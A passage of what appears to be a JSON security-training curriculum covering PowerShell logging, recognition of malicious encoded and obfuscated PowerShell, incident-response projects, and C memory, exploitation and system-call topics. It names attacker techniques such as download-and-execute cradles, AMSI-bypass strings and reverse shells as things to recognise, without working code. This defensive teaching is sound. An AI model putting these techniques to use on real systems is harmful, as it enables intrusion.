    "d": 3,
    "why": "These controls decide whether you can see what PowerShell ran.",
    "learn": [
     [
      "Concepts",
      "Script Block Logging (event 4104); Module Logging (4103); Transcription; AMSI; Constrained Language Mode; WDAC and AppLocker; Just Enough Administration (JEA); the PowerShell v2 downgrade risk; Windows PowerShell vs PowerShell 7 logging; code signing; execution-policy limits; Protected Event Logging"
     ],
     [
      "Commands",
      "$ExecutionContext.SessionState.LanguageMode; Get-ExecutionPolicy -List; Get-WinEvent for 4104; Get-AuthenticodeSignature; Get-WindowsOptionalFeature (PowerShell v2); New-PSSessionConfigurationFile (JEA; read)"
     ],
     [
      "Techniques",
      "enable script block logging and transcription in a lab through policy; find 4104 events and read the logged script; verify the language mode"
     ]
    ],
    "dep": "Done when: in a lab VM you have enabled script block logging, run a harmless script, found it in event 4104, and can explain what AMSI and Constrained Language Mode do.",
    "r": "PowerShell the Blue Team (Microsoft)",
    "u": "https://devblogs.microsoft.com/powershell/powershell-the-blue-team/",
    "more": [
     {
      "l": "MITRE ATT&CK: PowerShell (T1059.001)",
      "u": "https://attack.mitre.org/techniques/T1059/001/"
     },
     {
      "l": "about_Logging_Windows",
      "u": "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging_windows"
     }
    ],
    "video": [
     {
      "l": "Defending against PowerShell attacks (Lee Holmes)",
      "u": "https://classcentral.com/classroom/youtube-defending-against-powershell-attacks-lee-holmes-138475",
      "n": "Logging, AMSI and language modes"
     },
     {
      "l": "The Detection Series: PowerShell detection and security",
      "u": "https://classcentral.com/course/youtube-the-detection-series-powershell-408291",
      "n": "Detection strategies"
     },
     {
      "l": "Investigating PowerShell attacks (BruCON 0x06: Matt Hastings and Ryan Kazanciyan)",
      "u": "https://classcentral.com/classroom/youtube-brucon-0x06-investigating-powershell-attacks-matt-hastings-ryan-kazanciyan-155349",
      "n": "What attacks leave behind"
     }
    ]
   },
   {
    "t": "Recognizing malicious PowerShell — encoded commands and obfuscation",
    "sub": "D · Defense and attack recognition",
    "d": 3,
    "why": "Most Windows intrusions you investigate will include PowerShell, so you must read it safely. Analyze samples only in an isolated VM, never by pasting them into your own console.",
    "learn": [
     [
      "Concepts",
      "-EncodedCommand (-enc) takes base64 of UTF-16LE; -ExecutionPolicy Bypass, -NoProfile, -WindowStyle Hidden, -NonInteractive; IEX and Invoke-Expression; download cradles (Net.WebClient DownloadString, Invoke-WebRequest piped to IEX, Start-BitsTransfer); reflection and Add-Type; [Reflection.Assembly]::Load; AMSI-bypass strings (recognize only); string obfuscation (concatenation, -join, -f format, -replace, backticks, [char] codes, reordered format strings); compressed payloads (DeflateStream plus base64); LOLBins launching PowerShell (Office, wscript, mshta); parent and child anomalies; ATT&CK T1059.001 and T1027"
     ],
     [
      "Techniques",
      "decode -enc by hand (base64, then UTF-16LE); replace IEX with Write-Output to see the payload without running it; extract IOCs (URLs, IPs, paths); write a detection idea"
     ]
    ],
    "dep": "Done when: you can decode a -EncodedCommand sample, de-obfuscate a layered one-liner without executing it, list its IOCs, and say which event IDs and fields would have caught it.",
    "r": "MITRE ATT&CK: PowerShell (T1059.001)",
    "u": "https://attack.mitre.org/techniques/T1059/001/",
    "more": [
     {
      "l": "CyberChef",
      "u": "https://gchq.github.io/CyberChef/"
     },
     {
      "l": "LOLBAS Project",
      "u": "https://lolbas-project.github.io/"
     }
    ],
    "video": [
     {
      "l": "PowerShell exploitation, PowerSploit, BloodHound and obfuscation (talk)",
      "u": "https://classcentral.com/classroom/youtube-powershell-exploitation-powersploit-bloodhound-powershellmafia-obfuscation-138437",
      "n": "The attacker's side, plus event IDs and auditing"
     },
     {
      "l": "Malware Analysis (Reversing Hub, YouTube, 8 parts)",
      "u": "https://classcentral.com/course/youtube-malware-analysis-63975",
      "n": "Parts 1 and 2: deobfuscating VBS and PowerShell from a real Emotet sample"
     },
     {
      "l": "Introducing DeepBlueCLI: PowerShell for hunting through Windows event logs (Derbycon 2016, 49 minutes)",
      "u": "https://classcentral.com/course/youtube-211-introducing-deepbluecli-a-powershell-module-for-hunt-teaming-via-windows-event-logs-eric-conrad-257471",
      "n": "Detecting obfuscation in logs"
     },
     {
      "l": "Investigating PowerShell attacks (BruCON 0x06: Matt Hastings and Ryan Kazanciyan)",
      "u": "https://classcentral.com/classroom/youtube-brucon-0x06-investigating-powershell-attacks-matt-hastings-ryan-kazanciyan-155349",
      "n": "A case study and the artifacts PowerShell leaves behind"
     }
    ]
   },
   {
    "t": "Quality, testing and supply-chain care",
    "sub": "D · Defense and attack recognition",
    "d": 2,
    "why": "Admin scripts run with high privilege, and bad or poisoned scripts are a breach.",
    "learn": [
     [
      "Tools",
      "PSScriptAnalyzer (Invoke-ScriptAnalyzer, rules); Pester (Describe, It, Should, Mock, Invoke-Pester); Set-StrictMode; PowerShell Gallery (Find-Module, Install-Module, Get-InstalledModule); code signing; Test-ModuleManifest"
     ],
     [
      "Techniques",
      "lint your scripts; test with Pester; pin module versions; never run a script copied from the web without reading it; check module publishers and download counts"
     ]
    ],
    "dep": "Done when: PSScriptAnalyzer reports no errors on your scripts and you have Pester tests for one function.",
    "r": "PSScriptAnalyzer (GitHub)",
    "u": "https://github.com/PowerShell/PSScriptAnalyzer",
    "more": [
     {
      "l": "Pester",
      "u": "https://pester.dev/"
     },
     {
      "l": "PowerShell Gallery",
      "u": "https://www.powershellgallery.com/"
     }
    ],
    "video": []
   },
   {
    "t": "Project: Windows triage collector",
    "sub": "E · Proof projects",
    "d": 3,
    "why": "It proves live-response knowledge and safe scripting in one tool.",
    "learn": [
     [
      "Techniques",
      "processes with parent and command line; services; scheduled tasks; Run keys; local administrators; listening ports with owners; recent logons; DNS cache; JSON output; SHA-256 of the output; no external dependencies; read-only actions only"
     ]
    ],
    "dep": "Done when: your repository has the script, a sample run on a lab VM, and a README that explains each artifact and what a bad result looks like.",
    "r": "Get-CimInstance",
    "u": "https://learn.microsoft.com/en-us/powershell/module/cimcmdlets/get-ciminstance",
    "more": [
     {
      "l": "PSScriptAnalyzer (GitHub)",
      "u": "https://github.com/PowerShell/PSScriptAnalyzer"
     }
    ],
    "video": [
     {
      "l": "PowerShell for Incident Responders (BSides Cincinnati 2015, 19 parts)",
      "u": "https://classcentral.com/classroom/youtube-bsidescincy-2015-03-powershell-for-incident-responders-jesse-lands-258170",
      "n": "Live response, scripted searches, version table and patches"
     },
     {
      "l": "Old Dog, New Tricks: forensics with PowerShell (Jared Atkinson, 44CON, 39 minutes)",
      "u": "https://classcentral.com/course/youtube-old-dog-new-tricks-forensics-with-powershell-presented-by-jared-atkinson-164017",
      "n": "PowerForensics and live forensics with .NET and the Windows API"
     }
    ]
   },
   {
    "t": "Project: failed-logon and process-creation report",
    "sub": "E · Proof projects",
    "d": 2,
    "why": "It proves event-log analysis, which is the core Windows IR skill.",
    "learn": [
     [
      "Techniques",
      "Get-WinEvent with FilterHashtable; 4625 counts by source IP and account; 4688 with command line; 7045 service installs; CSV or HTML output; a note on what each finding means"
     ]
    ],
    "dep": "Done when: your repository has the script, sample output from a lab host, and a README that explains each finding.",
    "r": "Get-WinEvent",
    "u": "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.diagnostics/get-winevent",
    "more": [
     {
      "l": "Windows Security Log Encyclopedia",
      "u": "https://www.ultimatewindowssecurity.com/securitylog/encyclopedia/"
     }
    ],
    "video": [
     {
      "l": "Parsing Event Logs for Free with PowerShell (PowerShell Summit 2023)",
      "u": "https://classcentral.com/course/youtube-powershell-summit-2023-parsing-event-logs-for-free-by-phil-bossman-335731",
      "n": "Practical event-log analysis with PowerShell"
     },
     {
      "l": "Windows Event Logs: Zero to Hero (BSides Detroit 2017, 14 parts)",
      "u": "https://classcentral.com/classroom/youtube-windows-event-logs-zero-to-hero-nate-guagenti-adam-swan-138502",
      "n": "Which logs to collect and forward, and why"
     }
    ]
   },
   {
    "t": "Project: encoded-command analysis write-up",
    "sub": "E · Proof projects",
    "d": 3,
    "why": "It proves you can read attacker PowerShell safely, which is the skill interviewers test.",
    "learn": [
     [
      "Techniques",
      "decode three benign or defanged samples; de-obfuscate each layer; list IOCs; map to ATT&CK; write detection ideas with the event IDs involved; never execute the samples on your host"
     ]
    ],
    "dep": "Done when: your public write-up covers three samples with the decoding steps, IOCs, ATT&CK mapping and detection ideas.",
    "r": "MITRE ATT&CK: PowerShell (T1059.001)",
    "u": "https://attack.mitre.org/techniques/T1059/001/",
    "more": [
     {
      "l": "CyberChef",
      "u": "https://gchq.github.io/CyberChef/"
     }
    ],
    "video": [
     {
      "l": "Malware Analysis (Reversing Hub, YouTube, 8 parts)",
      "u": "https://classcentral.com/course/youtube-malware-analysis-63975",
      "n": "Deobfuscation walk-throughs"
     },
     {
      "l": "Introducing DeepBlueCLI: PowerShell for hunting through Windows event logs (Derbycon 2016, 49 minutes)",
      "u": "https://classcentral.com/course/youtube-211-introducing-deepbluecli-a-powershell-module-for-hunt-teaming-via-windows-event-logs-eric-conrad-257471",
      "n": "Detecting obfuscation and key indicators in event logs"
     }
    ]
   }
  ],
  "guide": "Start with Kamil Pro's PowerShell for IT Professionals for the language. Then watch the incident-response talks in this order: PowerShell for Incident Responders, Windows Event Logs Zero to Hero, DeepBlueCLI, Defending against PowerShell Attacks, Investigating PowerShell Attacks. Analyze malicious samples only inside an isolated VM.",
  "courses": [
   {
    "l": "PowerShell for IT Professionals (free course, 20 to 30 minute videos, YouTube)",
    "u": "https://www.classcentral.com/course/youtube-powershell-for-it-professionals-116679",
    "n": "Beginner course for administrators: help system, objects, pipeline, scripting"
   },
   {
    "l": "Best free PowerShell courses (Class Central guide: Microsoft Learn path, John Savill's Master Class, Kamil Pro, PowerShell Koans)",
    "u": "https://classcentral.com/report/?p=83735",
    "n": "A curated list with level and workload for each"
   },
   {
    "l": "PowerShell for Incident Responders (BSides Cincinnati 2015, 19 parts)",
    "u": "https://classcentral.com/classroom/youtube-bsidescincy-2015-03-powershell-for-incident-responders-jesse-lands-258170",
    "n": "Live response, scripted searches, version table and patches"
   },
   {
    "l": "Windows Event Logs: Zero to Hero (BSides Detroit 2017, 14 parts)",
    "u": "https://classcentral.com/classroom/youtube-windows-event-logs-zero-to-hero-nate-guagenti-adam-swan-138502",
    "n": "Which logs to collect and forward, and why"
   },
   {
    "l": "Introducing DeepBlueCLI: PowerShell for hunting through Windows event logs (Derbycon 2016, 49 minutes)",
    "u": "https://classcentral.com/course/youtube-211-introducing-deepbluecli-a-powershell-module-for-hunt-teaming-via-windows-event-logs-eric-conrad-257471",
    "n": "Detecting obfuscation and key indicators in event logs"
   },
   {
    "l": "Defending against PowerShell attacks (Lee Holmes)",
    "u": "https://classcentral.com/classroom/youtube-defending-against-powershell-attacks-lee-holmes-138475",
    "n": "Logging, AMSI and language modes from a PowerShell team member"
   },
   {
    "l": "Investigating PowerShell attacks (BruCON 0x06: Matt Hastings and Ryan Kazanciyan)",
    "u": "https://classcentral.com/classroom/youtube-brucon-0x06-investigating-powershell-attacks-matt-hastings-ryan-kazanciyan-155349",
    "n": "A case study and the artifacts PowerShell leaves behind"
   },
   {
    "l": "Parsing Event Logs for Free with PowerShell (PowerShell Summit 2023)",
    "u": "https://classcentral.com/course/youtube-powershell-summit-2023-parsing-event-logs-for-free-by-phil-bossman-335731",
    "n": "Practical event-log analysis with PowerShell"
   },
   {
    "l": "Old Dog, New Tricks: forensics with PowerShell (Jared Atkinson, 44CON, 39 minutes)",
    "u": "https://classcentral.com/course/youtube-old-dog-new-tricks-forensics-with-powershell-presented-by-jared-atkinson-164017",
    "n": "PowerForensics and live forensics with .NET and the Windows API"
   },
   {
    "l": "The Detection Series: PowerShell detection and security",
    "u": "https://classcentral.com/course/youtube-the-detection-series-powershell-408291",
    "n": "Adversarial abuse and defense strategies"
   },
   {
    "l": "PowerShell exploitation, PowerSploit, BloodHound and obfuscation (talk)",
    "u": "https://classcentral.com/classroom/youtube-powershell-exploitation-powersploit-bloodhound-powershellmafia-obfuscation-138437",
    "n": "The attacker side, plus PowerShell event IDs and auditing"
   }
  ]
 },
 {
  "id": 5,
  "code": "C",
  "title": "C",
  "tagline": "Where memory bugs, exploits and shellcode come from.",
  "level": "Level 2 · Write",
  "why": "C and its memory model are the root of most vulnerabilities, the language of exploits and shellcode, and the base for reading operating-system and malware code.",
  "canDo": "Write and debug programs of a few hundred lines, explain exactly how memory is laid out and how common bugs happen, read compiler and gdb output, and exploit then fix simple bugs in a lab.",
  "stop": [
   "Large C projects and build systems beyond make",
   "Advanced heap-exploitation techniques",
   "Kernel modules and drivers",
   "Embedded-specific C",
   "Writing weaponized exploits"
  ],
  "gate": "your repository with the four C projects, including the write-up of the three bugs.",
  "subs": [
   "A · The language",
   "B · Memory and the machine",
   "C · Operating-system interfaces",
   "D · Bugs, exploits and defenses",
   "E · Proof projects"
  ],
  "topics": [
   {
    "t": "Program structure and the toolchain",
    "sub": "A · The language",
    "d": 1,
    "why": "You must know what the compiler produced to read exploits and disassembly.",
    "learn": [
     [
      "Concepts",
      "translation unit; header vs source file; #include, #define, #ifdef; macros and their pitfalls (side effects, missing parentheses); the four compile stages (preprocess, compile, assemble, link); object files; static vs shared libraries; ELF sections (.text, .data, .bss, .rodata, .plt, .got); the symbol table; linking order"
     ],
     [
      "Commands",
      "gcc or clang (-Wall, -Wextra, -Werror, -g, -O0, -O2, -std=c11, -o, -c, -I, -L, -l, -E, -S); make (target, prerequisite, recipe, variables); objdump (-d, -M intel, -s, -t); readelf (-h, -S, -l, -s, -d); nm; strings; ldd; file; size"
     ],
     [
      "Techniques",
      "compile with warnings on and fix every one; produce assembly with -S; list sections and symbols of a binary"
     ]
    ],
    "dep": "Done when: you can compile a program through the four stages by hand, list its sections and symbols with readelf and nm, and explain what the linker did.",
    "r": "Beej's Guide to C",
    "u": "https://beej.us/guide/bgc/",
    "more": [
     {
      "l": "Modern C (free book)",
      "u": "https://gustedt.gitlabpages.inria.fr/modern-c/"
     },
     {
      "l": "GNU make manual",
      "u": "https://www.gnu.org/software/make/manual/"
     },
     {
      "l": "GCC documentation",
      "u": "https://gcc.gnu.org/onlinedocs/"
     }
    ],
    "video": [
     {
      "l": "CS50x: Harvard's Introduction to Computer Science (free lectures)",
      "u": "https://cs50.harvard.edu/x/",
      "n": "Lecture 1: C (compiling, make, the toolchain)"
     }
    ]
   },
   {
    "t": "Types, integers and bit operations",
    "sub": "A · The language",
    "d": 2,
    "why": "Integer bugs (overflow, signedness, truncation) are a top vulnerability class, and protocol parsing depends on byte order.",
    "learn": [
     [
      "Classes and types",
      "int8_t to int64_t, uint8_t to uint64_t, size_t, ssize_t, intptr_t, char (signedness varies), long, long long, bool"
     ],
     [
      "Concepts",
      "sizeof; signed vs unsigned; integer promotion and the usual arithmetic conversions; signed overflow is undefined behavior while unsigned wraps; casts; endianness; alignment and padding; undefined, unspecified and implementation-defined behavior"
     ],
     [
      "Syntax",
      "+ - * / % ++ -- = == != < > && || ! & | ^ ~ << >> ?: sizeof, casts"
     ],
     [
      "Functions",
      "htons, htonl, ntohs, ntohl"
     ],
     [
      "Techniques",
      "mask and shift to pack and unpack fields; check for overflow before arithmetic; detect endianness at runtime"
     ]
    ],
    "dep": "Done when: you can write a function that safely adds two size_t values and detects overflow, and explain why `if (len < 100)` with a negative signed len is dangerous.",
    "r": "Beej's Guide to C",
    "u": "https://beej.us/guide/bgc/",
    "more": [
     {
      "l": "cppreference: integer types",
      "u": "https://en.cppreference.com/w/c/types/integer"
     },
     {
      "l": "SEI CERT C: Integers (INT)",
      "u": "https://wiki.sei.cmu.edu/confluence/display/c/Rule+04.+Integers+%28INT%29"
     }
    ],
    "video": [
     {
      "l": "CS50x: Harvard's Introduction to Computer Science (free lectures)",
      "u": "https://cs50.harvard.edu/x/",
      "n": "Lectures 1 and 2"
     }
    ]
   },
   {
    "t": "Control flow, functions and function pointers",
    "sub": "A · The language",
    "d": 2,
    "why": "Function pointers are what exploits overwrite, and variadic functions are how format-string bugs exist.",
    "learn": [
     [
      "Syntax",
      "if, else; switch and fall-through; for, while, do; break, continue; goto for error cleanup; function prototypes; pass by value; return values; static functions and variables; recursion and stack depth; variadic functions (stdarg: va_list, va_start, va_arg, va_end); function pointers (declaration, arrays of them, callbacks, qsort's comparator)"
     ],
     [
      "Concepts",
      "the call stack; scope and lifetime; linkage (static, extern); inline"
     ],
     [
      "Techniques",
      "use function pointers for callbacks and jump tables; use goto cleanup for error paths"
     ]
    ],
    "dep": "Done when: you can write qsort with a custom comparator and a jump table of three handlers, and explain why a function pointer stored on the stack is an attack target.",
    "r": "Beej's Guide to C",
    "u": "https://beej.us/guide/bgc/",
    "more": [
     {
      "l": "cppreference: variadic functions",
      "u": "https://en.cppreference.com/w/c/variadic"
     }
    ],
    "video": [
     {
      "l": "CS50x: Harvard's Introduction to Computer Science (free lectures)",
      "u": "https://cs50.harvard.edu/x/",
      "n": "Lecture 1"
     },
     {
      "l": "Pointers in C for Absolute Beginners, full course (freeCodeCamp, YouTube, 23 parts)",
      "u": "https://classcentral.com/classroom/freecodecamp-pointers-in-c-for-absolute-beginners-full-course-199520",
      "n": "The function-pointers part"
     }
    ]
   },
   {
    "t": "Pointers, arrays and strings",
    "sub": "A · The language",
    "d": 3,
    "why": "Every memory-corruption bug is a pointer or array misuse.",
    "learn": [
     [
      "Concepts",
      "a pointer is an address; & and *; pointer arithmetic; arrays decay to pointers; arrays vs pointers (sizeof differs); multi-dimensional arrays; pointer to pointer; void*; NULL; const correctness; pointer to struct (->); dangling and wild pointers; strings are NUL-terminated char arrays; string literals are read-only"
     ],
     [
      "Techniques",
      "draw memory boxes for each declaration; swap values through pointers; walk a buffer with pointer arithmetic; bound every access"
     ]
    ],
    "dep": "Done when: you can draw the memory for `char *argv[]`, implement strlen, strcpy and memcmp yourself, and explain why sizeof(arr) and sizeof(ptr) differ.",
    "r": "Beej's Guide to C",
    "u": "https://beej.us/guide/bgc/",
    "more": [
     {
      "l": "Harvard CS50x (memory week)",
      "u": "https://cs50.harvard.edu/x/"
     },
     {
      "l": "Modern C",
      "u": "https://gustedt.gitlabpages.inria.fr/modern-c/"
     }
    ],
    "video": [
     {
      "l": "Pointers in C for Absolute Beginners, full course (freeCodeCamp, YouTube, 23 parts)",
      "u": "https://classcentral.com/classroom/freecodecamp-pointers-in-c-for-absolute-beginners-full-course-199520",
      "n": "Pointers, array decay, pointers to pointers"
     },
     {
      "l": "CS50x: Harvard's Introduction to Computer Science (free lectures)",
      "u": "https://cs50.harvard.edu/x/",
      "n": "Lecture 4: Memory"
     }
    ]
   },
   {
    "t": "The C standard library — unsafe and safe functions",
    "sub": "A · The language",
    "d": 3,
    "why": "These functions are the origin of buffer overflows and format-string bugs.",
    "learn": [
     [
      "Functions",
      "unsafe — gets, strcpy, strcat, sprintf, vsprintf, scanf(\"%s\"), strncpy (does not always NUL-terminate), atoi (no error check), system, popen, tmpnam, mktemp, printf(user_string); safer — fgets, strncat, snprintf, strlcpy awareness, memcpy, memmove, memset (and explicit_bzero for secrets), strcmp, strncmp, memcmp (and constant-time comparison for secrets), strchr, strstr, strtok_r, strtol, strtoul (with errno and endptr), perror, strerror"
     ],
     [
      "Concepts",
      "NUL termination; off-by-one; truncation; always check return values; printf format specifiers (%s, %d, %u, %x, %p, %n, %c, %ld, %zu); errno"
     ],
     [
      "Libraries",
      "stdio.h, stdlib.h, string.h, stdint.h, stddef.h, errno.h, ctype.h, limits.h, time.h, assert.h"
     ],
     [
      "Techniques",
      "read input with fgets and strip the newline; parse numbers with strtol and check endptr and errno; always pass a size"
     ]
    ],
    "dep": "Done when: you can rewrite a program that uses gets, strcpy and sprintf with fgets, snprintf and explicit lengths, and explain each original bug.",
    "r": "SEI CERT C: Characters and Strings (STR)",
    "u": "https://wiki.sei.cmu.edu/confluence/display/c/Rule+07.+Characters+and+Strings+%28STR%29",
    "more": [
     {
      "l": "cppreference: byte strings",
      "u": "https://en.cppreference.com/w/c/string/byte"
     },
     {
      "l": "printf(3) man page",
      "u": "https://man7.org/linux/man-pages/man3/printf.3.html"
     }
    ],
    "video": [
     {
      "l": "A Deep Look at Stack Buffer Overflows and Format String Vulnerabilities (Philip Polstra, SecureWV 2018, about 3 hours)",
      "u": "https://classcentral.com/course/youtube-class-2-02-a-deep-look-at-stack-buffer-overflows-and-format-string-vulnerabilities-philip-polstra-256303",
      "n": "Why unsafe string and printf use leads to vulnerabilities"
     },
     {
      "l": "Format string vulnerability tutorial (CryptoCat, YouTube, 9 parts)",
      "u": "https://classcentral.com/classroom/youtube-format-string-vulnerability-floor-mat-store-intigriti-1337up-live-ctf-2023-408224",
      "n": "A format-string bug in practice"
     }
    ]
   },
   {
    "t": "Memory layout, stack frames and calling conventions",
    "sub": "B · Memory and the machine",
    "d": 3,
    "why": "You cannot understand an exploit or a mitigation without this picture.",
    "learn": [
     [
      "Concepts",
      "virtual address space (text, data, bss, heap, stack, mmap region, kernel); stack growth direction; the stack frame (return address, saved frame pointer, locals, arguments); calling conventions (System V AMD64: rdi, rsi, rdx, rcx, r8, r9, result in rax; 32-bit cdecl passes arguments on the stack; Windows x64: rcx, rdx, r8, r9); caller-saved vs callee-saved registers; 16-byte stack alignment; function prologue and epilogue (push rbp; mov rbp, rsp; leave; ret); /proc/PID/maps"
     ],
     [
      "Concepts",
      "mitigations — ASLR, PIE, NX or DEP, stack canaries, RELRO (partial and full), FORTIFY_SOURCE; control-flow integrity and shadow stacks (concept)"
     ],
     [
      "Tools",
      "checksec, readelf -l, cat /proc/self/maps"
     ],
     [
      "Techniques",
      "print the addresses of locals, heap and code to see ASLR; read a stack frame in gdb"
     ]
    ],
    "dep": "Done when: you can draw the stack at the moment a function with a 16-byte buffer is called, mark the return address, and say which mitigation stops a simple overwrite and why.",
    "r": "pwn.college",
    "u": "https://pwn.college/",
    "more": [
     {
      "l": "Nightmare (free course)",
      "u": "https://guyinatuxedo.github.io/"
     },
     {
      "l": "x86 assembly guide (University of Virginia)",
      "u": "https://www.cs.virginia.edu/~evans/cs216/guides/x86.html"
     },
     {
      "l": "checksec (GitHub)",
      "u": "https://github.com/slimm609/checksec.sh"
     },
     {
      "l": "Smashing the Stack for Fun and Profit",
      "u": "http://phrack.org/issues/49/14.html"
     }
    ],
    "video": [
     {
      "l": "A Deep Look at Stack Buffer Overflows and Format String Vulnerabilities (Philip Polstra, SecureWV 2018, about 3 hours)",
      "u": "https://classcentral.com/course/youtube-class-2-02-a-deep-look-at-stack-buffer-overflows-and-format-string-vulnerabilities-philip-polstra-256303",
      "n": "Registers, calling conventions, stacks"
     },
     {
      "l": "Binary Exploitation / Memory Corruption playlist (LiveOverflow, YouTube)",
      "u": "https://www.youtube.com/@LiveOverflow",
      "n": "Binary Exploitation playlist"
     },
     {
      "l": "Reverse Engineering with Ghidra, class 1 (Hackaday U, YouTube)",
      "u": "https://classcentral.com/course/youtube-hackadayu-reverse-engineering-with-ghidra-class-1-139514",
      "n": "x86-64 architecture review"
     }
    ]
   },
   {
    "t": "Dynamic memory and the heap",
    "sub": "B · Memory and the machine",
    "d": 3,
    "why": "Heap bugs drive many real-world exploits, and sanitizers catch them early.",
    "learn": [
     [
      "Functions",
      "malloc, calloc, realloc, free, memset, memcpy, posix_memalign"
     ],
     [
      "Concepts",
      "heap vs stack lifetime; ownership; leaks; use-after-free; double free; heap buffer overflow; uninitialized memory; off-by-one; realloc pitfalls; checking every allocation for NULL; integer overflow in size calculations (use calloc for arrays); glibc malloc at concept level (chunks, metadata, tcache, bins)"
     ],
     [
      "Tools",
      "valgrind (memcheck), AddressSanitizer (-fsanitize=address), UndefinedBehaviorSanitizer"
     ],
     [
      "Techniques",
      "set pointers to NULL after free; check every allocation; use calloc for arrays; run under ASan"
     ]
    ],
    "dep": "Done when: you can write programs that show a leak, a use-after-free and a double free, catch each with ASan or Valgrind, and fix them.",
    "r": "AddressSanitizer",
    "u": "https://clang.llvm.org/docs/AddressSanitizer.html",
    "more": [
     {
      "l": "Valgrind manual",
      "u": "https://valgrind.org/docs/manual/manual.html"
     },
     {
      "l": "Beej's Guide to C",
      "u": "https://beej.us/guide/bgc/"
     }
    ],
    "video": [
     {
      "l": "Pointers in C for Absolute Beginners, full course (freeCodeCamp, YouTube, 23 parts)",
      "u": "https://classcentral.com/classroom/freecodecamp-pointers-in-c-for-absolute-beginners-full-course-199520",
      "n": "The malloc part"
     },
     {
      "l": "CS50x: Harvard's Introduction to Computer Science (free lectures)",
      "u": "https://cs50.harvard.edu/x/",
      "n": "Lecture 4: Memory (malloc, free, leaks)"
     }
    ]
   },
   {
    "t": "Structs, unions, enums and binary formats",
    "sub": "B · Memory and the machine",
    "d": 2,
    "why": "File formats and packets are structs on the wire, and parsers are where the bugs live.",
    "learn": [
     [
      "Syntax",
      "struct, typedef, nested structs, arrays of structs, flexible array members, union, enum, bit-fields, designated initializers, offsetof, __attribute__((packed))"
     ],
     [
      "Concepts",
      "padding and alignment; sizeof(struct); endianness in files; length fields; tagged unions; type confusion"
     ],
     [
      "Techniques",
      "define structs for an ELF header or a simple packet and parse a buffer with bounds checks; compare sizeof with the on-disk layout; never cast an unchecked buffer to a struct pointer without checking its length"
     ]
    ],
    "dep": "Done when: you can parse a custom 12-byte packet header from a buffer into a struct, validating the length field before reading any payload.",
    "r": "Beej's Guide to C",
    "u": "https://beej.us/guide/bgc/",
    "more": [
     {
      "l": "elf(5) man page",
      "u": "https://man7.org/linux/man-pages/man5/elf.5.html"
     },
     {
      "l": "cppreference: struct declaration",
      "u": "https://en.cppreference.com/w/c/language/struct"
     }
    ],
    "video": [
     {
      "l": "Reverse Engineering with Ghidra, class 3 (Hackaday U, YouTube)",
      "u": "https://classcentral.com/course/youtube-hackadayu-reverse-engineering-with-ghidra-class-3-139509",
      "n": "Structs, pointers and enums as they look in assembly"
     },
     {
      "l": "PE File Format Basics for Malware Analysis and Reverse Engineering (Dr Josh Stroschein)",
      "u": "https://classcentral.com/classroom/youtube-mm-08-pe-file-format-basics-for-malware-analysis-and-reverse-engineering-306606",
      "n": "A real binary format"
     }
    ]
   },
   {
    "t": "Files and low-level I/O",
    "sub": "C · Operating-system interfaces",
    "d": 2,
    "why": "Race conditions and unsafe temporary files are classic privilege-escalation bugs.",
    "learn": [
     [
      "Functions",
      "fopen, fclose, fread, fwrite, fgets, fputs, fprintf, fseek, ftell, fflush, feof, ferror; open, close, read, write, lseek, fstat, stat, lstat, chmod, chown, unlink, rename, mkdir, opendir, readdir, mkstemp, realpath, access, dup, dup2, fcntl, mmap, munmap"
     ],
     [
      "Concepts",
      "file descriptors (0, 1, 2); buffered vs unbuffered I/O; short reads and writes; errno; flags (O_RDONLY, O_CREAT, O_EXCL, O_NOFOLLOW); TOCTOU (check then use); symlink attacks; umask"
     ],
     [
      "Techniques",
      "read a file in chunks and handle short reads; open with O_EXCL and O_NOFOLLOW; call fstat on the open descriptor instead of stat on the path"
     ]
    ],
    "dep": "Done when: you can write cat, a file copy with correct short-read handling, and a temporary-file creation that is safe against symlink races.",
    "r": "open(2) man page",
    "u": "https://man7.org/linux/man-pages/man2/open.2.html",
    "more": [
     {
      "l": "SEI CERT C: Input Output (FIO)",
      "u": "https://wiki.sei.cmu.edu/confluence/display/c/Rule+09.+Input+Output+%28FIO%29"
     },
     {
      "l": "Beej's Guide to C",
      "u": "https://beej.us/guide/bgc/"
     }
    ],
    "video": [
     {
      "l": "Reverse Engineering with Ghidra, class 3 (Hackaday U, YouTube)",
      "u": "https://classcentral.com/course/youtube-hackadayu-reverse-engineering-with-ghidra-class-3-139509",
      "n": "File operations in assembly and system calls"
     }
    ]
   },
   {
    "t": "Processes, signals and system calls",
    "sub": "C · Operating-system interfaces",
    "d": 3,
    "why": "Shells, shellcode, privilege escalation and sandboxing are all system calls, and strace is your best reverse-engineering friend.",
    "learn": [
     [
      "Functions",
      "fork, execve, execl, execv, execvp, wait, waitpid, exit, _exit, getpid, getppid, getuid, geteuid, setuid, setgid, pipe, dup2, kill, signal, sigaction, alarm, system, popen, syscall"
     ],
     [
      "Concepts",
      "system calls vs library calls; the kernel and user boundary; the fork and exec model; descriptor inheritance; environment passing (envp); setuid programs and dropping privileges; async-signal-safety; zombie processes; why system() leads to shell injection; x86-64 syscall numbers (read 0, write 1, open 2, execve 59, exit 60)"
     ],
     [
      "Tools",
      "strace, ltrace"
     ],
     [
      "Techniques",
      "write a mini shell (read, fork, exec, wait); connect two children with a pipe; trace an unknown program and list its syscalls; drop privileges correctly"
     ]
    ],
    "dep": "Done when: you can write a tiny shell that runs a command with arguments and supports one pipe, and read an strace of an unknown binary to say what it touches.",
    "r": "syscalls(2) man page",
    "u": "https://man7.org/linux/man-pages/man2/syscalls.2.html",
    "more": [
     {
      "l": "Linux syscall table (x86-64)",
      "u": "https://filippo.io/linux-syscall-table/"
     },
     {
      "l": "execve(2) man page",
      "u": "https://man7.org/linux/man-pages/man2/execve.2.html"
     },
     {
      "l": "strace",
      "u": "https://strace.io/"
     }
    ],
    "video": [
     {
      "l": "Reverse Engineering with Ghidra, class 3 (Hackaday U, YouTube)",
      "u": "https://classcentral.com/course/youtube-hackadayu-reverse-engineering-with-ghidra-class-3-139509",
      "n": "x86-64 system calls"
     }
    ]
   },
   {
    "t": "Sockets and network programming",
    "sub": "C · Operating-system interfaces",
    "d": 3,
    "why": "Network daemons, bind and reverse shells, and many exploits live here, and reading them requires this.",
    "learn": [
     [
      "Functions",
      "socket, bind, listen, accept, connect, send, recv, sendto, recvfrom, close, shutdown, setsockopt (SO_REUSEADDR, SO_RCVTIMEO), getsockopt, select, poll, epoll (read), getaddrinfo, freeaddrinfo, getnameinfo, inet_pton, inet_ntop, htons, htonl, getpeername, getsockname"
     ],
     [
      "Classes and types",
